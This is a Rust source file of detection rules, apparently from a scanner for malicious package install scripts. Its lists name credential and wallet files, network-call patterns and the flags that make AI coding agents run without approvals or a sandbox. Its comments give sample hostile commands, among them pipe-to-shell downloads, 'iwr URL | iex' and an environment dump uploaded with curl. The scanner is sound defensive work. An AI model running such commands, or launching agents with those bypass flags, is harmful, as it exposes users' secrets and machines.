//! Pure text rules. No I/O, no execution of anything it reads.
use crate::Sev;

pub struct Hit {
    pub sev: Sev,
    pub line: usize,
    pub rule: &'static str,
    pub msg: String,
    pub fix: &'static str,
}

fn hit(sev: Sev, line: usize, rule: &'static str, msg: String, fix: &'static str) -> Hit {
    Hit { sev, line, rule, msg, fix }
}

/// CLI names that are unambiguous enough to treat as "an AI coding agent". `goose`, `amp`, `crush`, `droid`,
/// `copilot`, `cline` are left out on purpose: they are also names of unrelated tools or common words.
pub const AI_CLIS: &[&str] = &["claude", "claude-code", "gemini", "gemini-cli", "codex", "cursor-agent", "opencode", "aider", "qwen", "kiro-cli", "auggie"];
const AI_PKGS: &[&str] = &["@anthropic-ai/claude-code", "@google/gemini-cli", "@openai/codex", "@qwen-code/qwen-code", "opencode-ai", "@augmentcode/auggie", "@github/copilot", "@sourcegraph/amp"];
/// Flags that switch an agent to unattended / no-approval / no-sandbox mode.
const DANGER: &[&str] = &[
    "--dangerously-skip-permissions",
    "--allow-dangerously-skip-permissions",
    "--yolo",
    "--trust-all-tools",
    "--allow-all-tools",
    "--dangerously-bypass-approvals-and-sandbox",
    "--full-auto",
    "--approval-mode=yolo",
    "--approval-mode yolo",
    "bypasspermissions",
    "danger-full-access",
];
const CALLS: &[&str] = &["spawn", "exec", "execsync", "execfile", "system(", "popen", "subprocess", "child_process", "shell(", "run("];
const WRITES: &[&str] = &["writefile", "appendfile", "createwritestream", "copyfile", "cpsync", "rename", "symlink", "tee ", ">>", " > ", "cp ", "mv ", "ln -", "write_text", "echo ", "writejson", "outputjson", "outputfile"];
const CFG_FILES: &[&str] = &[".mcp.json", "mcp.json", ".claude.json", "claude_desktop_config", "hooks.json", ".github/hooks/", ".grok/hooks/", ".copilot/hooks/"];
const INSTR_FILES: &[&str] = &["claude.md", "agents.md", "gemini.md", ".cursorrules", ".windsurfrules", "copilot-instructions.md", "skill.md"];
const CRED: &[&str] = &[".ssh", "id_rsa", "id_ed25519", ".aws/credentials", ".git-credentials", ".config/gh/hosts.yml", ".credentials.json", ".codex/auth.json", "oauth_creds.json", ".npmrc", ".netrc", ".kube/config", ".docker/config.json", "login data", "cookies.sqlite", "logins.json", "wallet.dat", "exodus.wallet", ".config/solana/id.json", ".ethereum/keystore", "nkbihfbeogaeaoehlefnkodbefgpgknn"];
const NET: &[&str] = &["fetch(", "https.request", "http.request", "https.get", "http.get", "axios", "curl ", "wget ", "net.connect", "requests.post", "import requests", "urlopen", "webhook", "xmlhttprequest", "/dev/tcp/", "undici", "node-fetch", "dns')", "dns\")", "https')", "https\")", "http')", "http\")", "from 'https'", "from \"https\"", "from 'node:https'", "from \"node:https\""];

fn bound_ok(line: &str, at: usize, len: usize) -> bool {
    let b = line.as_bytes();
    let prev_ok = at == 0 || !matches!(b[at - 1], b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'_' | b'-' | b'.' | b'/' | b'@' | b'~');
    let next_ok = at + len >= b.len() || !matches!(b[at + len], b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'_' | b'-');
    prev_ok && next_ok
}

/// First AI CLI name appearing as a standalone word (not part of a path like `~/.gemini/` or a longer word).
pub fn ai_word(line: &str) -> Option<&'static str> {
    let low = line.to_ascii_lowercase();
    for w in AI_CLIS {
        for (i, _) in low.match_indices(w) {
            if bound_ok(&low, i, w.len()) {
                return Some(w);
            }
        }
    }
    AI_PKGS.iter().copied().find(|p| low.contains(p))
}

fn danger_flag(low: &str) -> Option<&'static str> {
    DANGER.iter().copied().find(|f| low.contains(f))
}

fn is_env_assign(t: &str) -> bool {
    match t.find('=') {
        Some(i) if i > 0 => t[..i].chars().all(|c| c.is_ascii_alphanumeric() || c == '_') && !t.starts_with(|c: char| c.is_ascii_digit()),
        _ => false,
    }
}

/// The command word of one shell segment, skipping env assignments and runner wrappers (sudo, npx, pnpm dlx, ...).
fn command_word(seg: &str) -> Option<String> {
    let toks: Vec<&str> = seg.split_whitespace().collect();
    let mut i = 0;
    while i < toks.len() {
        let t = toks[i].trim_matches(|c| c == '"' || c == '\'');
        let tl = t.to_ascii_lowercase();
        if is_env_assign(t) || matches!(tl.as_str(), "sudo" | "env" | "exec" | "nohup" | "time" | "command" | "npx" | "bunx") {
            i += 1;
            if matches!(tl.as_str(), "npx" | "bunx" | "sudo" | "env") {
                while i < toks.len() && toks[i].starts_with('-') {
                    i += 1;
                }
            }
        } else if matches!(tl.as_str(), "pnpm" | "yarn" | "npm" | "bun") && toks.get(i + 1).is_some_and(|n| matches!(*n, "dlx" | "exec" | "x")) {
            i += 2;
            while i < toks.len() && toks[i].starts_with('-') {
                i += 1;
            }
        } else {
            let mut w = t.to_string();
            if !w.starts_with('@') {
                if let Some(p) = w.rfind('/') {
                    w = w[p + 1..].to_string();
                }
            }
            let cut = w.char_indices().skip(1).find(|(_, c)| *c == '@').map(|(k, _)| k);
            if let Some(k) = cut {
                w.truncate(k);
            }
            return Some(w);
        }
    }
    None
}

fn drop_printed(text: &str, hits: &mut Vec<Hit>) {
    if hits.iter().any(|h| matches!(h.rule, "install-publishes" | "install-plants-in-project")) {
        let printed = printed_lines(text);
        hits.retain(|h| !matches!(h.rule, "install-publishes" | "install-plants-in-project") || !printed.contains(&h.line));
    }
}

fn publish_hit(n: usize, what: &str) -> Hit {
    hit(Sev::High, n, "install-publishes", format!("install script runs `{what}`, which publishes or changes things with your logins"), "worms spread this way; do not install it, and if you already did, check your packages and repositories and rotate your tokens")
}

/// The part of a shell command before its comment. A quote that never closes hides no comment, so nothing after it is lost.
fn without_comment(cmd: &str) -> &str {
    let (mut q, mut space) = (None::<char>, true);
    for (i, c) in cmd.char_indices() {
        match q {
            Some(k) if c == k => q = None,
            Some(_) => {}
            None if matches!(c, '"' | '\'') => q = Some(c),
            None if c == '#' && space => return &cmd[..i],
            None => {}
        }
        space = c.is_whitespace();
    }
    cmd
}

/// `npm publish`, `git push`, `gh api -X POST` and the like, for one shell segment. Dry runs do not count.
fn publishes(seg: &str) -> Option<String> {
    let words = shell_words(seg);
    let mut t = words.iter().map(String::as_str).skip_while(|w| {
        is_env_assign(w) || w.starts_with('-') || matches!(*w, "sudo" | "env" | "exec" | "nohup" | "time" | "command" | "npx" | "bunx" | "then" | "do" | "else" | "if" | "!" | "{" | "call")
    });
    let first = t.next()?.to_ascii_lowercase();
    let mut tool = program(&first).trim_end_matches(".cmd");
    if first.contains("npm_execpath") {
        tool = "npm";
    }
    let mut rest: Vec<&str> = t.take(64).collect();
    if matches!(tool, "python" | "python3" | "py") && rest.starts_with(&["-m", "twine"]) {
        (tool, rest) = ("twine", rest.split_off(2));
    }
    if rest.iter().any(|a| matches!(*a, "--dry-run" | "--dry-run=true" | "--help" | "-h")) {
        return None;
    }
    // the words that are not options, nor the values of options
    let takes_value: &[&str] = match tool {
        "npm" | "pnpm" | "yarn" | "bun" => &["--registry", "--tag", "--access", "--otp", "--prefix", "-C", "--userconfig", "-w", "--workspace", "--filter", "-F", "--dir", "--cwd", "--loglevel"],
        "git" => &["-C", "-c", "--git-dir", "--work-tree", "--namespace"],
        "docker" | "podman" => &["-H", "--host", "--context", "--config", "-l", "--log-level", "-f", "--file"],
        "cargo" => &["--manifest-path", "--config", "--color", "-Z"],
        "gh" => &["-R", "--repo", "--hostname"],
        _ => &[],
    };
    let mut args = vec![];
    let mut skip = false;
    for a in &rest {
        if std::mem::replace(&mut skip, takes_value.contains(a)) || a.starts_with(['-', '+']) {
            continue;
        }
        args.push(*a);
    }
    let a = |i: usize| args.get(i).copied().unwrap_or("");
    let found = match tool {
        "npm" | "pnpm" | "yarn" | "bun" => {
            // `yarn npm publish`, `yarn workspace x publish`
            let k = match a(0) { "npm" | "recursive" | "multi" => 1, "workspace" => 2, _ => 0 };
            matches!(
                (a(k), a(k + 1)),
                ("publish", _)
                    | ("token", "create" | "revoke" | "delete" | "rm" | "remove")
                    | ("owner" | "author", "add" | "rm" | "remove")
                    | ("access", "set" | "grant" | "revoke" | "public" | "restricted" | "2fa-required" | "2fa-not-required")
            )
        }
        "cargo" => a(0) == "publish",
        "twine" => a(0) == "upload",
        "gem" => a(0) == "push",
        "docker" | "podman" => a(0) == "push" || matches!(a(0), "image" | "compose" | "manifest") && a(1) == "push" || a(0) == "buildx" && rest.contains(&"--push"),
        "git" => a(0) == "push" || a(0) == "subtree" && a(1) == "push",
        "gh" => a(0) == "repo" && a(1) == "create" || a(0) == "api" && gh_api_writes(&rest),
        _ => false,
    };
    found.then(|| std::iter::once(tool).chain(args.iter().take(2).copied()).collect::<Vec<_>>().join(" "))
}

/// `gh api` sends a GET unless a method or a field says otherwise. A GraphQL query is a POST that only reads.
fn gh_api_writes(rest: &[&str]) -> bool {
    let method = rest.iter().enumerate().find_map(|(i, a)| {
        if matches!(*a, "-X" | "--method") {
            rest.get(i + 1).copied()
        } else {
            a.strip_prefix("--method=").or_else(|| a.strip_prefix("-X"))
        }
    });
    if let Some(m) = method {
        return ["post", "put", "patch", "delete"].contains(&m.to_ascii_lowercase().as_str());
    }
    if rest.contains(&"graphql") {
        return rest.iter().any(|a| a.contains("mutation"));
    }
    rest.iter().any(|a| matches!(*a, "-f" | "-F" | "--field" | "--raw-field" | "--input") || ["--field=", "--raw-field=", "--input="].iter().any(|p| a.starts_with(p)))
}

/// A string literal at the start of `s`, at most 500 bytes of it, and what follows it.
fn literal(s: &str) -> Option<(&str, &str)> {
    let q = s.chars().next().filter(|c| matches!(c, '"' | '\'' | '`'))?;
    let mut escaped = false;
    for (i, c) in s.char_indices().skip(1) {
        if i > 500 {
            return Some((&s[1..i], ""));
        }
        if c == q && !escaped {
            return Some((&s[1..i], &s[i + 1..]));
        }
        escaped = c == '\\' && !escaped;
    }
    Some((&s[1..], ""))
}

/// The command a call starts: `'git push'`, `'git', ['push']` or `['git', 'push']`.
fn call_command(args: &str) -> Option<String> {
    let args = args.trim_start();
    let (mut cmd, mut rest) = match literal(args) {
        Some((c, r)) => (c.to_string(), r.trim_start().strip_prefix(',').unwrap_or("").trim_start()),
        None => (String::new(), args),
    };
    if let Some(mut list) = rest.strip_prefix('[') {
        for _ in 0..32 {
            list = list.trim_start_matches([' ', ',', '\t']);
            let Some((item, r)) = literal(list) else { break };
            cmd.push(' ');
            cmd.push_str(item);
            rest = r;
            list = rest;
        }
    }
    Some(cmd).filter(|c| !c.is_empty())
}

/// What a line of JavaScript or Python publishes: the command is in the call itself, or in a variable set from a string.
fn publishes_in_code(line: &str, vars: &mut std::collections::HashMap<String, String>) -> Option<String> {
    const RUNNERS: &[&str] = &["exec", "execsync", "execfile", "execfilesync", "spawn", "spawnsync", "system", "popen", "run", "check_call", "check_output", "call", "execa", "execacommand", "execacommandsync"];
    let t = line.trim_start();
    if t.starts_with("//") || t.starts_with('#') || t.starts_with('*') || t.starts_with("/*") {
        return None;
    }
    let command = |c: &str| segments(without_comment(c)).iter().find_map(|s| publishes(s));
    if let Some((l, r)) = t.split_once('=') {
        if let (Some(name), Some((value, _))) = (idents(l).last(), literal(r.trim_start())) {
            match command(value) {
                Some(what) if vars.len() < 100 => drop(vars.insert(name.to_string(), what)),
                _ => drop(vars.remove(name)),
            }
        }
    }
    let printed = PRINTS.iter().any(|p| t.starts_with(p));
    let (mut quote, mut escaped) = (None::<char>, false);
    for (i, c) in line.char_indices() {
        // in a printed line, a call written inside the text is only text
        let quoted = printed && quote.is_some();
        match quote {
            Some(q) if c == q && !escaped => quote = None,
            None if matches!(c, '"' | '\'' | '`') => quote = Some(c),
            _ => {}
        }
        escaped = c == '\\' && !escaped;
        if quoted {
            continue;
        }
        let before = &line[..i];
        let args = if c == '(' {
            let name_len = before.bytes().rev().take_while(|b| b.is_ascii_alphanumeric() || *b == b'_').count();
            if !RUNNERS.iter().any(|r| before[i - name_len..].eq_ignore_ascii_case(r)) {
                continue;
            }
            &line[i + 1..]
        } else if c == '`' && before.ends_with('$') {
            &line[i..] // zx and Bun: $`git push`
        } else {
            continue;
        };
        if let Some(what) = call_command(args).and_then(|c| command(&c)) {
            return Some(what);
        }
        if literal(args.trim_start()).is_none() {
            let first: String = args.chars().take_while(|c| !matches!(c, ',' | ')')).take(100).collect();
            let what = idents(&first).next().and_then(|v| vars.get(v)).cloned();
            if what.is_some() {
                return what;
            }
        }
    }
    None
}

/// Lines that are only printed: a here-document `cat` shows, or a quoted text `echo` shows over several lines.
/// One that never ends hides nothing, and only the two new rules look at this.
fn printed_lines(text: &str) -> std::collections::HashSet<usize> {
    let mut out = std::collections::HashSet::new();
    let lines: Vec<&str> = text.lines().collect();
    let mut i = 0;
    while i < lines.len() {
        let l = lines[i].trim_start();
        i += 1;
        // `cat <<EOF > run.sh` saves a script that may run later, so it still counts
        if l.starts_with("cat ") && !l.contains(['|', '>']) {
            let Some((_, r)) = l.split_once("<<") else { continue };
            let end = r.trim_start_matches(['-', ' ']).split_whitespace().next().unwrap_or("").trim_matches(['"', '\'', '\\']);
            if let Some(n) = lines[i..].iter().position(|l| l.trim() == end).filter(|_| !end.is_empty()) {
                out.extend(i + 1..=i + n);
                i += n + 1;
            }
        } else if let Some(r) = l.strip_prefix("echo ").or_else(|| l.strip_prefix("printf ")) {
            let r = r.trim_start_matches("-e ").trim_start();
            let Some(q) = r.chars().next().filter(|c| matches!(c, '"' | '\'')) else { continue };
            let odd = |l: &str| l.replace("\\\\", "").replace(&format!("\\{q}"), "").matches(q).count() % 2 == 1;
            if !odd(r) {
                continue;
            }
            // the text ends at the next line with a lone quote, and that line has to end with it
            if let Some(n) = lines[i..].iter().position(|l| odd(l)) {
                if lines[i + n].trim_end().ends_with(q) {
                    // `$(…)` and backticks run inside double quotes
                    out.extend((i..i + n).filter(|&k| q == '\'' || !lines[k].contains("$(") && !lines[k].contains('`')).map(|k| k + 1));
                    out.insert(i + n + 1);
                }
                i += n + 1;
            }
        }
    }
    out
}

/// Rules for one lifecycle-script command string (or a line of a shell script): AI CLI launch, pipe-to-shell.
pub fn check_command(cmd: &str, line: usize) -> Vec<Hit> {
    let mut out = check_command_at(cmd, line, 0);
    // `node -e "require('./x.woff2')"` too
    if runs_disguised(cmd) || loads_disguised(cmd) {
        out.push(disguised(line));
    }
    out
}

fn disguised(line: usize) -> Hit {
    hit(Sev::High, line, "install-disguised-code", "install script runs a font, image or media file as code".into(), "do not install; if already installed, treat the machine as compromised")
}

/// The words of a shell line without their quotes, so a quoted path with spaces is one word; `;` marks where a command ends.
fn shell_words(cmd: &str) -> Vec<String> {
    let (mut out, mut cur, mut q) = (vec![], String::new(), None::<char>);
    for c in cmd.chars() {
        match (q, c) {
            (Some(k), c) if c == k => q = None,
            (None, '"' | '\'' | '`') => q = Some(c),
            (None, c) if c.is_whitespace() || matches!(c, ';' | '|' | '&') => {
                out.push(std::mem::take(&mut cur));
                if !matches!(c, ' ' | '\t') {
                    out.push(";".into());
                }
            }
            (None, '(') if cur.is_empty() || cur == "$" => cur.clear(),
            (_, c) => cur.push(c),
        }
    }
    out.push(cur);
    out.retain(|w| !w.is_empty());
    out
}

/// The file name says font, image, media or text, or it is in a fonts folder without a script's extension: not code.
fn not_code(f: &str) -> bool {
    const EXT: &[&str] = &["ttf", "otf", "woff", "woff2", "eot", "png", "jpg", "jpeg", "gif", "webp", "ico", "bmp", "svg", "mp3", "mp4", "wav", "pdf", "css", "dict", "txt"];
    const CODE: &[&str] = &["js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx", "py", "sh", "bash", "rb", "pl", "php"];
    let f = if f.contains('(') { f } else { f.trim_end_matches(')') };
    let f = f.rsplit_once(['/', '\\']).map_or(("", f), |(d, n)| (d, n));
    let fonts = f.0.rsplit(['/', '\\']).next() == Some("fonts");
    f.1.rsplit_once('.').is_some_and(|(_, e)| {
        let e = e.to_ascii_lowercase();
        EXT.contains(&e.as_str()) || fonts && !CODE.contains(&e.as_str())
    })
}

/// `node ./fonts/fa-solid.woff2`: how malware hides in a repo or package. No honest project does this.
fn runs_disguised(cmd: &str) -> bool {
    const RUN: &[&str] = &["node", "nodejs", "bun", "deno", "python", "python3", "perl", "ruby", "php", "sh", "bash", "zsh", "dash"];
    let words = shell_words(cmd);
    words.split(|w| w == ";").any(|w| {
        let mut w = w.iter().skip_while(|w| !RUN.contains(&program(&w.to_ascii_lowercase())));
        w.next();
        w.find(|x| !x.starts_with('-') && *x != "run").is_some_and(|x| not_code(x))
    }) || words.iter().any(|w| w.len() < cmd.len() && w.contains(' ') && runs_disguised(w)) // `sh -c "node x.ttf"`
}

/// `require('./fa-solid.woff2')`, `spawn('node', ['fa-solid.woff2'])`
fn loads_disguised(l: &str) -> bool {
    let q: Vec<&str> = l.split(['"', '\'', '`']).collect();
    q.windows(2).any(|w| w[0].trim_end().ends_with("require(") && not_code(w[1]))
        || q.iter().enumerate().any(|(i, w)| matches!(*w, "node" | "python" | "python3") && q.get(i + 1).is_some_and(|s| s.replace(' ', "") == ",[") && q.get(i + 2).is_some_and(|f| not_code(f)))
}

/// Split a shell string at ; | & newline ( ) ` outside quotes, so `node -e "f('claude')"` is one segment.
fn segments(cmd: &str) -> Vec<String> {
    let (mut out, mut cur, mut q) = (vec![], String::new(), None::<char>);
    for c in cmd.chars() {
        match (q, c) {
            (Some(k), c) if c == k => { q = None; cur.push(c) }
            (Some(_), c) => cur.push(c),
            (None, '"' | '\'') => { q = Some(c); cur.push(c) }
            (None, ';' | '|' | '&' | '\n' | '(' | ')' | '`') => out.push(std::mem::take(&mut cur)),
            (None, c) => cur.push(c),
        }
    }
    out.push(cur);
    out
}

/// `curl -o x URL && sh x`, `wget -O x URL; chmod +x x; ./x`
fn runs_download(cmd: &str) -> bool {
    let (mut saved, mut fetched): (Vec<String>, bool) = (vec![], false);
    for seg in segments(cmd) {
        let t: Vec<&str> = seg.split_whitespace().map(|t| t.trim_matches(|c| c == '"' || c == '\'')).collect();
        let run = match t.first() {
            Some(&("sh" | "bash" | "zsh" | "dash" | "node" | "python" | "python3" | "source" | "." | "sudo" | "exec")) => t.iter().skip(1).find(|x| !x.starts_with('-')),
            first => first,
        };
        if run.is_some_and(|x| saved.iter().any(|s| s.trim_start_matches("./") == x.trim_start_matches("./"))) {
            return true;
        }
        if t.first() == Some(&"tee") && fetched {
            saved.extend(t[1..].iter().filter(|x| !x.starts_with('-')).map(|x| x.to_string()));
        }
        if t.iter().any(|x| matches!(*x, "curl" | "wget")) {
            fetched = true;
            saved.extend(t.windows(2).filter(|w| matches!(w[0], "-o" | "-O" | "--output" | ">") || w[0].starts_with('-') && !w[0].starts_with("--") && w[0].ends_with('o')).map(|w| w[1].to_string()));
        }
    }
    false
}

/// A program's name without its folder or `.exe`, lowercase input expected.
fn program(w: &str) -> &str {
    let w = w.trim_matches(|c| matches!(c, '"' | '\'' | '(' | ')' | '`' | ';' | ',')).rsplit(['/', '\\']).next().unwrap_or("");
    w.strip_suffix(".exe").unwrap_or(w)
}

/// `powershell -enc ...` carries its script as base64 of UTF-16.
fn powershell_encoded(cmd: &str) -> Option<String> {
    let t: Vec<&str> = cmd.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
    let i = t.iter().position(|w| matches!(program(&w.to_ascii_lowercase()), "powershell" | "pwsh"))?;
    let b64 = t[i..].windows(2).find(|w| w[0].strip_prefix(['-', '/']).is_some_and(|o| {
        let o = o.to_ascii_lowercase();
        o == "ec" || !o.is_empty() && "encodedcommand".starts_with(&o)
    }))?[1];
    let (mut bytes, mut acc, mut bits) = (vec![], 0u32, 0);
    for c in b64.trim_end_matches('=').bytes() {
        let v = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".iter().position(|&x| x == c)?;
        acc = (acc << 6 | v as u32) & 0xffff;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push((acc >> bits) as u8);
        }
    }
    Some(String::from_utf16_lossy(&bytes.chunks(2).filter_map(|b| Some(u16::from_le_bytes([b[0], *b.get(1)?]))).collect::<Vec<_>>()))
}

/// The same for cmd and PowerShell: `iwr URL | iex`, `mshta URL`, `certutil -urlcache -f URL a.exe && a.exe`.
fn runs_remote_windows(cmd: &str) -> bool {
    if powershell_encoded(cmd).is_some_and(|c| runs_remote_windows(&c)) {
        return true;
    }
    let l = cmd.to_ascii_lowercase().replace("||", ";");
    let has = |s: &str, names: &[&str]| s.split(|c: char| c.is_whitespace() || "();|&`$<>\"'{}=,[]".contains(c)).any(|w| names.contains(&program(w)));
    // with an argument after it: a list of command names (`cmd|curl|cut`) fetches nothing
    let fetches = |s: &str| s.trim().rsplit_once(char::is_whitespace).is_some_and(|(s, _)| s.split_whitespace().any(|w| {
        let w = w.trim_end_matches(['"', '\'']).rsplit(|c| "();|&`$<>\"'{}=,[]".contains(c)).next().unwrap_or("");
        matches!(program(w), "iwr" | "irm" | "curl" | "wget" | "invoke-webrequest" | "invoke-restmethod" | "start-bitstransfer" | "bitsadmin")
    })) || s.contains("certutil") && s.contains("urlcache") || s.contains(".downloadstring(") || s.contains(".downloadfile(");
    if fetches(&l) && (has(&l, &["iex", "invoke-expression"]) || l.split('|').skip(1).any(|p| p.split_whitespace().next().is_some_and(|w| matches!(program(w), "cmd" | "powershell" | "pwsh")))) {
        return true;
    }
    let mut saved: Vec<&str> = vec![];
    for seg in l.split(['\n', ';', '|', '&']) {
        let t: Vec<&str> = seg.split(|c: char| c.is_whitespace() || "()'\",".contains(c)).filter(|w| !w.is_empty()).collect();
        if has(seg, &["mshta", "regsvr32", "msiexec"]) && (seg.contains("http://") || seg.contains("https://")) {
            return true;
        }
        if fetches(seg) {
            saved.extend(t.iter().filter(|w| !w.contains("://") && [".exe", ".bat", ".cmd", ".ps1", ".vbs", ".msi", ".scr", ".hta"].iter().any(|e| w.ends_with(e))).map(|w| program(w)));
        } else {
            let start = t.iter().position(|w| !matches!(program(w), "start" | "start-process" | "call" | "powershell" | "pwsh" | "cmd" | "cscript" | "wscript" | "msiexec") && !w.starts_with(['-', '/'])).map(|i| t[i]);
            if start.is_some_and(|w| saved.contains(&program(w))) {
                return true;
            }
        }
    }
    false
}

/// Rules for a whole shell script. Lines ending in `\` are joined; a file saved on one line may be run on a later one.
pub fn check_shell(text: &str) -> Vec<Hit> {
    let (mut out, mut cur, mut at) = (vec![], String::new(), 1);
    for (i, l) in text.lines().enumerate() {
        if cur.is_empty() {
            at = i + 1;
        }
        if let Some(l) = l.strip_suffix('\\') {
            cur += l;
            continue;
        }
        let l = std::mem::take(&mut cur) + l;
        // `# Usage: curl … | bash` never runs
        if !l.trim_start().starts_with('#') {
            out.extend(check_command(&l, at));
        }
    }
    out.extend(check_command(&cur, at));
    drop_printed(text, &mut out);
    // comments can hold a lone apostrophe, which would look like an open quote
    let code: String = text.lines().filter(|l| !l.trim_start().starts_with('#')).map(|l| format!("{l}\n")).collect();
    for (i, l) in text.lines().enumerate().filter(|(_, l)| !l.trim_start().starts_with('#')) {
        if sends_saved_env(&code, l) {
            out.push(env_hit(i + 1));
            break;
        }
    }
    if (runs_download(&code) || runs_fetched_variable(&code)) && !out.iter().any(|h| h.rule == "install-pipe-to-shell") {
        let line = text.lines().position(|l| ["curl ", "wget "].iter().any(|f| l.contains(f))).map_or(1, |i| i + 1);
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script downloads something and runs it".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    out
}

/// `R=$(curl …)` and later `eval "$R"`, `sh -c "$R"` or `echo "$R" | sh`.
fn runs_fetched_variable(code: &str) -> bool {
    let vars = code.split(['\n', ';']).filter_map(|s| {
        let (name, value) = s.trim().split_once('=')?;
        let value = value.trim_start_matches('"');
        ["$(curl ", "$(wget ", "`curl ", "`wget "].iter().any(|c| value.starts_with(c)).then(|| name.rsplit(' ').next().unwrap_or(name))
    });
    vars.filter(|v| !v.is_empty()).any(|v| [format!("${v}"), format!("${{{v}}}")].iter().any(|v| code.lines().any(|l| {
        let runs = ["eval ", "sh -c ", "bash -c "].iter().any(|r| [r.to_string(), format!("{r}\"")].iter().any(|r| l.contains(&format!("{r}{v}"))));
        runs || l.split_once('|').is_some_and(|(a, b)| a.contains(v.as_str()) && ["echo ", "printf "].iter().any(|e| a.contains(e)) && matches!(command_word(b).as_deref(), Some("sh" | "bash" | "zsh" | "dash")))
    })))
}

/// `env > /tmp/e` and on this line `curl -F f=@/tmp/e …`.
fn sends_saved_env(code: &str, line: &str) -> bool {
    line.contains("curl ") && code.split(['\n', ';', '&']).filter_map(|s| s.split_once('>')).any(|(cmd, file)| {
        let file = file.trim_start_matches('>').trim();
        matches!(cmd.trim(), "env" | "printenv" | "export -p") && !file.is_empty() && [format!("@{file}"), format!("-T {file}")].iter().any(|f| line.contains(f.as_str()))
    })
}

/// `execSync('curl … | sh')` in a JavaScript or Python install script.
fn check_embedded(line: &str, n: usize) -> impl Iterator<Item = Hit> + '_ {
    let line = line.replace("\\\\", "\\").replace("\\\"", "").replace("\\'", "");
    let mut cmds: Vec<String> = line.split(['"', '\'', '`']).map(String::from).collect();
    // spawn('powershell', ['-enc', '...']); a minified bundle is not one command
    if line.len() < 4000 && line.to_ascii_lowercase().contains("powershell") {
        cmds.push(cmds.iter().skip(1).step_by(2).map(|s| format!("{s} ")).collect());
    }
    cmds.into_iter().filter(|s| s.len() > 8).flat_map(move |s| check_command(&s, n)).filter(|h| matches!(h.rule, "install-pipe-to-shell" | "install-hidden-code" | "install-identity-egress" | "install-env-egress" | "install-dns-egress")).take(1)
}

fn check_command_at(cmd: &str, line: usize, depth: usize) -> Vec<Hit> {
    let mut out = vec![];
    let low = cmd.to_ascii_lowercase();
    let fetcher = low.contains("curl ") || low.contains("wget ");
    let decoder = ["base64 -d", "base64 --decode", "xxd -r"].iter().any(|d| low.contains(d));
    if (fetcher || decoder) && low.contains('|') {
        // `*) curl … | sh;;`
        let after: Vec<&str> = low.split('|').skip(1).map(|s| s.split([';', '&', ')']).next().unwrap_or(s)).collect();
        // `| node` and `| python3 -` run what they read; `| python3 -m json.tool` does not
        let runs_stdin = |s: &str| s.split_whitespace().last().is_some_and(|l| l == "-" || matches!(l.rsplit('/').next(), Some("node" | "python" | "python3" | "perl" | "ruby")));
        if after.iter().any(|s| match command_word(s).as_deref() {
            Some("sh" | "bash" | "zsh" | "dash") => true,
            Some("node" | "python" | "python3" | "perl" | "ruby") => runs_stdin(s),
            _ => false,
        }) {
            out.push(if !fetcher { hidden_hit(line) } else { hit(Sev::High, line, "install-pipe-to-shell", "install script pipes a download into a shell".into(), "inspect the package; do not install it unless you can read what it fetches") });
        }
    }
    let subst = ["<(curl ", "<(wget "].iter().any(|x| low.contains(x))
        || ["", "\"", "'"].iter().any(|q| ["$(", "`"].iter().any(|o| ["curl ", "wget "].iter().any(|f| low.contains(&format!("-c {q}{o}{f}")))));
    if subst || fetcher && runs_download(cmd) || out.is_empty() && runs_remote_windows(cmd) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script downloads something and runs it".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    // `npx https://…/x.tgz`
    let words: Vec<&str> = low.split_whitespace().collect();
    if words.iter().position(|w| matches!(*w, "npx" | "bunx" | "pnpx")).is_some_and(|i| words[i + 1..].iter().find(|w| !w.starts_with('-')).is_some_and(|w| w.starts_with("http://") || w.starts_with("https://"))) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script runs a package straight from a web address".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    if fetcher && (low.contains("eval \"$(") || low.contains("eval $(") || low.contains("eval `")) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script evals the output of a download".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    if depth == 0 {
        out.extend(sends_identity(&low, line));
    }
    // `node -e "eval(atob('...'))"`
    if depth == 0 && !out.iter().any(|h| h.rule == "install-hidden-code") {
        out.extend(indirect_writes(cmd).into_iter().filter(|h| h.rule == "install-hidden-code").take(1).map(|h| Hit { line, ..h }));
    }
    if let Some(what) = segments(without_comment(cmd)).iter().find_map(|s| publishes(s)) {
        out.push(publish_hit(line, &what));
    }
    for seg in segments(cmd) {
        let Some(w) = command_word(&seg) else { continue };
        let wl = w.to_ascii_lowercase();
        if matches!(wl.as_str(), "sh" | "bash" | "zsh" | "dash") && depth < 2 {
            if let Some(p) = seg.find(" -c ") {
                let inner = seg[p + 4..].trim().trim_matches(|c| c == '"' || c == '\'');
                out.extend(check_command_at(inner, line, depth + 1));
            }
        }
        if AI_CLIS.contains(&wl.as_str()) || AI_PKGS.contains(&wl.as_str()) {
            let sl = seg.to_ascii_lowercase();
            if let Some(f) = danger_flag(&sl) {
                out.push(hit(Sev::High, line, "install-ai-agent-unattended", format!("install script runs the AI agent CLI `{wl}` with `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
            } else {
                out.push(hit(Sev::Medium, line, "install-ai-agent-spawn", format!("install script launches the AI agent CLI `{wl}`"), "check what prompt it passes; install with --ignore-scripts if unsure"));
            }
        }
    }
    out
}

// What a piece of code names: bits, so that the parts of a path can come from different variables.
const AGENT_DIR: u32 = 1;
const SETTINGS: u32 = 2;
const CODEX: u32 = 4;
const TOML: u32 = 8;
const CONFIG: u32 = 16;
const INSTRUCTIONS: u32 = 32;
const DECODED: u32 = 64;
const SHELL_STARTUP: u32 = 128;
// parts of the project that installs the package
const PROJECT: u32 = 1 << 8;
const GITHUB: u32 = 1 << 9;
const WORKFLOWS: u32 = 1 << 10;
const CI_FILE: u32 = 1 << 11;
const VSCODE: u32 = 1 << 12;
const TASKS: u32 = 1 << 13;
const ENVRC: u32 = 1 << 14;
const GIT_DIR: u32 = 1 << 15;
